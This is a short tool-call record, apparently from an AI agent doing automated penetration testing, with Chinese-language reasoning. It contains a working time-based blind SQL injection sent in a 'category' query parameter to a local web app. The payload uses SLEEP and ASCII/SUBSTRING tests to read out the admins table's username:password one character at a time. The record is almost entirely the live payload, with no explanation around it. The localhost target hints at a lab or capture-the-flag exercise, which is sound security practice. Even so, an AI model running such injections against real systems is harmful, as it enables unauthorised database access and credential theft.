# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提取admins表第3个字符ASCII值

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第3字符为m(109), 否则需继续二分","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"GET\", \"query-params\": \"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),3,1))=109,SLEEP(3),0)-- -\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 20, \"url\": \"http://127.0.0.1:32843/index.php\"}","human_readable_thought":"提取admins表第3个字符ASCII值","identifier":"sqli_time_blind_char3","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

